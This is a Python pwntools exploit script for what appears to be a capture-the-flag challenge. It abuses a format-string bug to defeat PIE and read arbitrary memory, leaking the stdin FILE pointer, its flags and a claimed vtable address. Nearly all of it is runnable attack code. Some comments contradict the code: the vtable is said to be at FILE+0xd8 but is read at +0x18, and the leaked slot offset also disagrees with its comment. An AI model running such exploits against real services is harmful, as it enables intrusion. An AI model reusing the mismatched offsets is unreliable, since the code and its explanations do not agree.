#!/usr/bin/env python3
from pwn import remote, context, p64, u64
import re

context.log_level = "error"

HOST = "challs.scriptsorcerers.xyz"
PORT = 10012

# This exact prefix is 8 bytes, so the appended p64(address)
# lands at positional argument 7 for this challenge.
FMT = b"FSOP%7$s"
PROMPT = b"Enter input: "


def recv_prompt(io):
    try:
        return io.recvuntil(PROMPT, timeout=3)
    except EOFError:
        return b""


def parse_gift(banner):
    match = re.search(rb"stdin\): (0x[0-9a-fA-F]+)", banner)
    if not match:
        raise RuntimeError(f"gift not found in banner: {banner!r}")
    return int(match.group(1), 16)


def leak_cstring(io, address):
    """Read a C-string at address through FSOP, preserving the raw response."""
    address_bytes = p64(address)

    # fgets() stops at an embedded newline, so do not send such an address.
    if b"\n" in address_bytes:
        raise RuntimeError(
            f"cannot send {address:#x}: p64(address) contains newline"
        )

    payload = FMT + address_bytes
    if len(FMT) != 8:
        raise AssertionError("FMT must stay exactly 8 bytes")

    io.sendline(payload)
    response = recv_prompt(io)
    if not response:
        raise RuntimeError("connection closed while reading response")

    # The program prints:
    #   FSOP + bytes read by %s + raw p64(address) + '\nData: ...'
    before_data = response.split(b"\nData:", 1)[0]
    if not before_data.startswith(b"FSOP"):
        raise RuntimeError(f"unexpected response: {response!r}")

    body = before_data[len(b"FSOP"):]
    address_suffix = address_bytes.rstrip(b"\x00")

    if address_suffix and not body.endswith(address_suffix):
        raise RuntimeError(
            f"could not separate leak from appended address; response={response!r}"
        )

    leaked = body[:-len(address_suffix)] if address_suffix else body
    return leaked, response


def as_qword(raw):
    return u64(raw[:8].ljust(8, b"\x00"))


def main():
    io = remote(HOST, PORT)
    try:
        banner = recv_prompt(io)
        print(f"banner: {banner!r}")

        gift = parse_gift(banner)
        base = gift - 0x4030
        slot = base + 0x4020

        print(f"gift: {gift:#x}")
        print(f"PIE base: {base:#x}")
        print(f"stdin slot: {slot:#x}")

        # 1) Read the qword stored at PIE+0x4030.
        slot_raw, slot_response = leak_cstring(io, slot)
        stdin_ptr = as_qword(slot_raw)
        print(f"slot raw: {slot_raw.hex()}")
        print(f"stdin FILE*: {stdin_ptr:#x}")
        print(f"slot response: {slot_response!r}")

        # 2) Read the first bytes of the FILE object.
        file_raw, file_response = leak_cstring(io, stdin_ptr)
        flags = as_qword(file_raw) & 0xffffffff
        print(f"FILE raw: {file_raw.hex()}")
        print(f"FILE._flags: {flags:#x}")
        print(f"FILE response: {file_response!r}")

        if flags != 0xFBAD2088:
            print("[!] Warning: FILE._flags differs from the expected glibc stdin value")

        # 3) glibc x86-64 _IO_FILE_plus stores its vtable at FILE+0xd8.
        vtable_field = stdin_ptr + 0x18
        vtable_raw, vtable_response = leak_cstring(io, vtable_field)
        vtable = as_qword(vtable_raw)
        print(f"vtable field: {vtable_field:#x}")
        print(f"vtable raw: {vtable_raw.hex()}")
        print(f"vtable: {vtable:#x}")
        print(f"vtable response: {vtable_response!r}")
    finally:
        io.close()


if __name__ == "__main__":
    main()
